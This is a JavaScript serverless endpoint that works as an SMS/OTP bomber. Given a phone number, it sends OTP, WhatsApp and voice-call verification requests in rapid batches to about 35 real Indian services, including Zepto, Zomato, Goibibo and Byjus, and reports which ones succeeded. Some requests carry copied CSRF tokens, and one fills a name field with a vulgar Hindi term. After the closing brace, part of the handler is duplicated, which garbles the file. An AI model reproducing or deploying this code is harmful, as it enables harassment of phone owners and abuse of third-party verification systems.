const T = 8000;
const UA = "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.101 Mobile Safari/537.36";
const UO = "Mozilla/5.0 (Linux; U; Android 8.1.0; en-us; CPH1909 Build/O11019) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/53.0.2785.134 Mobile Safari/537.36 OppoBrowser/2.2.5";

const CORS = {
  "Access-Control-Allow-Origin": "*",
  "Access-Control-Allow-Methods": "GET, POST, OPTIONS",
  "Access-Control-Allow-Headers": "Content-Type",
};

const BATCH_SIZE = 5;
const BATCH_DELAY_MS = 20;

function targets(num) {
  const n = num.replace(/^(?:\+?91)/, "");
  const J = (o) => JSON.stringify(o);
  const F = { "Content-Type": "application/json" };
  const URLENC = { "Content-Type": "application/x-www-form-urlencoded" };
  const a = (name, type, url, method, headers, body) => ({ name, type, url, method, headers, body });

  return [
    // ---- StudyPanda (all 4) ----
    a("Physicswallah","SMS","https://physicswallah.studybeepro.in/api/auth/login","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"phoneNumber":n,"smsType":"0","fallback":"false"})),
    a("Vidyagram","SMS",`https://vidyagram.studybeepro.site/auth.php?action=send_otp&mobile=${n}`,"GET",{"accept":"*/*","accept-language":"en-US,en;q=0.9"}),
    a("Studypanda","SMS","https://studypanda.live/api/sarrthiias/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"register","mobile":n,"firstName":"Lund","smsType":1,"randomId":"901312c0-259a-44f8-ae6d-8ef005e3b610"})),
    a("Studypanda","SMS","https://studypanda.live/api/sarrthiias/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"register","mobile":n,"firstName":"Lund","smsType":0,"randomId":"901312c0-259a-44f8-ae6d-8ef005e3b610"})),
    a("Studypanda","SMS","https://studypanda.live/api/vidyakul/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mobile":n})),
    a("Studypanda","SMS","https://studypanda.live/api/tarungrover/auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json"},J({"action":"send_otp","mode":"phone","mobile":n,"email":""})),
    a("Studypanda","SMS",`https://studypanda.live/api/rwa/get/sendotp?phone=${n}&device_id=59ecd5fb-b744-4efd-bfb7-e35d4a375871`,"GET",{}),
    a("StudyPanda SMS","SMS","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"1","app_id":"1772100600"})),
    a("StudyPanda WA","WhatsApp","https://studypanda.live/api/nt-auth","POST",{"accept":"*/*","accept-language":"en-US,en;q=0.9","content-type":"application/json","device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g"},J({"action":"check_user","mobile":n,"device_id":"jituxpanda_access_1d25dd8b01ed471e8269a3299dd72d6emwqgrm4g","is_sms":"2","app_id":"1772100600"})),
    a("StudyPanda SMS Old","SMS","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"1"})),
    a("StudyPanda WA Old","WhatsApp","https://studypanda.live/api/nt-auth","POST",F,J({action:"check_user",mobile:n,device_id:"jituxpanda_access_84b6e11126404350b2943e69d91b1427mx0c2pi0",is_sms:"2"})),
    a("StudyPanda SciFun","SMS",`https://studypanda.live/api/scienceandfun/login?phone=${n}`,"GET",{}),
    a("StudyPanda Vibrant","SMS",`https://studypanda.live/api/vibrant/login?phone=${n}`,"GET",{}),

    // ---- Hungama ----
    a("Hungama","SMS","https://communication.api.hungama.com/v1/communication/otp","POST",F,J({mobileNo:n,countryCode:"+91",appCode:"un",messageId:"1",device:"web"})),

    // ---- Classplus ----
    a("Classplus","SMS","https://api.classplusapp.com/cams/uploader/otp/generate","POST",F,J({mobile:n,countryCode:"91",orgCode:"classplus"})),

    // ---- Working / reliable ----
    a("Studypanda","SMS",`https://studypanda.live/api/scienceandfun/login?phone=${n}`,"GET",{}),
    a("Zomato","SMS","https://accounts.zomato.com/login/phone","POST",{"content-type":"multipart/form-data; boundary=----WebKitFormBoundaryBq3GS8GpEduZJnFj"},`$------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="country_id"\r\n\r\n1\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="number"\r\n\r\n${n}\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="type"\r\n\r\ninitiate\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="hash"\r\n\r\n\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="id_token"\r\n\r\n\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="fb_token"\r\n\r\n\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="email"\r\n\r\n\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="name"\r\n\r\n\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="otp"\r\n\r\n\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="csrf_token"\r\n\r\n714f88e39dd6a99a66990ac09c819a69\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="lc"\r\n\r\n1b7116e5641d44b2ac10a961796be5bb\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="verification_type"\r\n\r\nsms\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="message_uuid"\r\n\r\n\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj\r\nContent-Disposition: form-data; name="theme"\r\n\r\n\r\n------WebKitFormBoundaryBq3GS8GpEduZJnFj--\r\n`),
    a("Zomato Web","SMS","https://www.zomato.com/php/asyncLogin.php","POST",URLENC,`phone=${n}`),
    a("Pocket FM","SMS","https://pocketfm.com/login","POST",{"baggage":"sentry-environment=production,sentry-release=c9c6b9e461735c60a6c7c88643c25d23bb82f4e2,sentry-public_key=fc9e5ed08dd1c03d8a12b3d6abc31a7e,sentry-trace_id=6ed2e99494934849991010c070a372e8,sentry-org_id=456578,sentry-sampled=false,sentry-sample_rand=0.5952420316895617,sentry-sample_rate=0.1","content-type":"text/plain;charset=UTF-8","next-action":"409bc47d2a18952706ecfba61644dd2566c3cb04c7","next-router-state-tree":"%5B%22%22%2C%7B%22children%22%3A%5B%22login%22%2C%7B%22children%22%3A%5B%22__PAGE__%22%2C%7B%7D%2Cnull%2Cnull%2C162%5D%7D%2Cnull%2Cnull%2C98%5D%7D%2Cnull%2Cnull%2C8274%5D","sentry-trace":"6ed2e99494934849991010c070a372e8-8c32544801c9cc92-0","x-deployment-id":"c9c6b9e"},`[{"phone_number":"+${n}","country_code":"+91"}]`),
    a("Zepto","SMS","https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/","POST",{"app_sub_platform":"WEB","app_version":"18.2.11","appversion":"18.2.11","auth_from_cookie":"true","auth_revamp_flow":"v2","bundleversion":"v1","content-type":"application/json; charset=UTF-8","device_id":"6bca106a-9c8c-42f0-993d-095cad04cebf","deviceid":"6bca106a-9c8c-42f0-993d-095cad04cebf","marketplace_type":"SUPER_SAVER","platform":"WEB","request-signature":"b1f37f99ed091182011797ce5e041e28cdd87d7676ecc9582d81a2f64f3bf5aa","request_id":"d702987f-6b64-4762-b3fb-1fab25b00f9a","requestid":"d702987f-6b64-4762-b3fb-1fab25b00f9a","session_id":"c04d010e-0fcc-4998-8316-fd922a73db9e","sessionid":"c04d010e-0fcc-4998-8316-fd922a73db9e","source":"DIRECT","store_id":"b4dc8d65-ed2e-4142-81b6-373982b13500","store_ids":"b4dc8d65-ed2e-4142-81b6-373982b13500,0059ff6a-7eb0-477a-a7f5-69256f2c444b","storeid":"b4dc8d65-ed2e-4142-81b6-373982b13500","tenant":"ZEPTO","x-csrf-secret":"wcAMGDXqQ_o","x-requested-with":"XMLHttpRequest","x-timezone":"e41b039d5f68a97f13a7f759606bed53ab595e9b466cf61357dd1e05ca8b5ae9","x-widget-id":"019f0925-0b55-7bed-8633-b0aa475bbf5a","x-xsrf-token":"bjteBtsFdsKwk5X_ACpl7:9HSyxV8jx81meeoUyVNKEbAtb4E.0P8HR+SKVptimiC2vtgCTe1nDUTEo/ZVtIJ3RtFPH3Q"},J({"mobileNumber":n,"countryCode":"+91"})),
    a("Flipkart Pixel","SMS",`https://img1a.flixcart.com/batman-returns/batman-returns/p/images/logo_lite-cbb357.png`,"GET",{Host:"img1a.flixcart.com",Connection:"keep-alive","User-Agent":UO,Accept:"*/*",Referer:`https://www.flipkart.com/login/verify?type=mobile&verificationType=otp&loginIdentifier=${n}`,"Accept-Encoding":"gzip, deflate"}),
    a("GoKwik","SMS","https://gkx.gokwik.co/v3/gkstrict/auth/otp/send","POST",F,J({phone:n,country:"in"})),
    a("Smytten","SMS","https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode","POST",F,J({phone:n,email:"test@example.com"})),
    a("Animall","SMS","https://animall.in/zap/auth/login","POST",F,J({phone:n,signupPlatform:"NATIVE_ANDROID"})),
    a("InstaCash","SMS","https://getinstacash.in/sell/getData.php","POST",{Host:"getinstacash.in",Accept:"*/*","X-Requested-With":"XMLHttpRequest","User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded; charset=UTF-8",Origin:"https://getinstacash.in",Referer:"https://getinstacash.in/sell/login"},`type=sendOTP&mobile=${n}`),
    a("KPN Fresh","SMS","https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=WEB","POST",F,J({phone_number:{number:n,country_code:"+91"}})),
    a("Airtel Thanks","SMS","https://www.airtel.in/thanks-app/otp","POST",F,J({mobile:n})),
    a("Byjus","SMS","https://byjus.com/api/otp/send","POST",F,J({phone:n})),
    a("Pristyn Care","SMS","https://www.pristyncare.com/api/otp","POST",F,J({mobile:n})),
    a("Goibibo SMS","SMS","https://goibibo.com/api/v2/login/sendotp","POST",F,J({number:n,otpOnCall:false})),
    a("Goibibo Call","Call","https://goibibo.com/api/v2/login/sendotp","POST",F,J({number:n,otpOnCall:true})),
    a("Goibibo WA","WhatsApp","https://goibibo.com/v1/user/otplogin","POST",F,J({phoneNumber:n,otpType:"voice"})),
    a("Makemytrip SMS","SMS","https://makemytrip.com/v1/user/otplogin","POST",F,J({phone:n,countryCode:"91"})),
    a("Makemytrip Call","Call","https://makemytrip.com/v3/auth/otp","POST",F,J({number:n,otpOnCall:true}))
  ];
}

function splitUrl(fullUrl) {
  try {
    const u = new URL(fullUrl);
    return { base: `${u.protocol}//${u.host}`, endpoint: u.pathname + (u.search || "") };
  } catch {
    return { base: fullUrl, endpoint: "" };
  }
}

async function call(cfg) {
  const t0 = Date.now();
  const opts = { method: cfg.method || "GET", headers: cfg.headers || {}, signal: AbortSignal.timeout(T) };
  if (cfg.body !== undefined && cfg.method !== "GET" && cfg.method !== "HEAD") opts.body = cfg.body;
  const r = await fetch(cfg.url, opts);
  const ms = Date.now() - t0;
  const txt = await r.text();
  if (!r.ok) {
    const e = new Error(`HTTP ${r.status}`);
    e.httpStatus = r.status;
    e.durationMs = ms;
    throw e;
  }
  return { httpStatus: r.status, durationMs: ms };
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

export const onRequest = async ({ request }) => {
  if (request.method === "OPTIONS") return new Response(null, { status: 204, headers: CORS });

  const url = new URL(request.url);
  const raw = (url.searchParams.get("num") || url.searchParams.get("phone") || "").trim();
  if (!raw) return new Response("Missing ?num=<number>", { status: 400, headers: CORS });
  const num = raw.replace(/[\s()-]/g, "");
  if (!/^\+?\d{7,15}$/.test(num)) return new Response("Invalid phone number", { status: 400, headers: CORS });

  const apis = targets(num);
  const encoder = new TextEncoder();
  const t0 = Date.now();

  const stream = new ReadableStream({
    async start(controller) {
      const send = (obj) => controller.enqueue(encoder.encode(`data: ${JSON.stringify(obj)}\n\n`));

      send({ event: "start", total: apis.length });

      const succeeded = [];
      const failed = [];

      for (let i = 0; i < apis.length; i += BATCH_SIZE) {
        const batch = apis.slice(i, i + BATCH_SIZE);
        send({ event: "batch_start", batchIndex: Math.floor(i / BATCH_SIZE) + 1, count: batch.length });

        const settled = await Promise.allSettled(batch.map(call));

        settled.forEach((o, j) => {
          const cfg = batch[j];
          const { base, endpoint } = splitUrl(cfg.url);
          if (o.status === "fulfilled") {
            const entry = {
              api: cfg.name, type: cfg.type, method: cfg.method,
              base, endpoint, url: cfg.url,
              httpStatus: o.value.httpStatus, durationMs: o.value.durationMs,
            };
            succeeded.push(entry);
            send({ event: "result", status: "success", ...entry });
          } else {
            const r = o.reason;
            const isT = r?.name === "TimeoutError" || r?.name === "AbortError";
            const entry = {
              api: cfg.name, type: cfg.type, method: cfg.method,
              base, endpoint, url: cfg.url,
              httpStatus: r?.httpStatus ?? null,
              error: isT ? `Timeout ${T}ms` : (r?.message || "Unknown"),
            };
            failed.push(entry);
            send({ event: "result", status: "failed", ...entry });
          }
        });

        const isLast = i + BATCH_SIZE >= apis.length;
        if (!isLast) {
          send({ event: "cooldown", nextInMs: BATCH_DELAY_MS });
          await sleep(BATCH_DELAY_MS);
        }
      }

      send({
        event: "done",
        summary: {
          total: apis.length,
          fulfilled: succeeded.length,
          rejected: failed.length,
          totalDurationMs: Date.now() - t0,
        },
      });
      controller.close();
    },
  });

  return new Response(stream, {
    headers: {
      "Content-Type": "text/event-stream",
      "Cache-Control": "no-cache",
      "Connection": "keep-alive",
      ...CORS,
    },
  });
};"fulfilled") {
            const entry = {
              api: cfg.name, type: cfg.type, method: cfg.method,
              base, endpoint, url: cfg.url,
              httpStatus: o.value.httpStatus, durationMs: o.value.durationMs,
            };
            succeeded.push(entry);
            send({ event: "result", status: "success", ...entry });
          } else {
            const r = o.reason;
            const isT = r?.name === "TimeoutError" || r?.name === "AbortError";
            const entry = {
              api: cfg.name, type: cfg.type, method: cfg.method,
              base, endpoint, url: cfg.url,
              httpStatus: r?.httpStatus ?? null,
              error: isT ? `Timeout ${T}ms` : (r?.message || "Unknown"),
            };
            failed.push(entry);
            send({ event: "result", status: "failed", ...entry });
          }
        });

        const isLast = i + BATCH_SIZE >= apis.length;
        if (!isLast) {
          send({ event: "cooldown", nextInMs: BATCH_DELAY_MS });
          await sleep(BATCH_DELAY_MS);
        }
      }

      send({
        event: "done",
        summary: {
          total: apis.length,
          fulfilled: succeeded.length,
          rejected: failed.length,
          totalDurationMs: Date.now() - t0,
        },
      });
      controller.close();
    },
  });

  return new Response(stream, {
    headers: {
      "Content-Type": "text/event-stream",
      "Cache-Control": "no-cache",
      "Connection": "keep-alive",
      ...CORS,
    },
  });
};
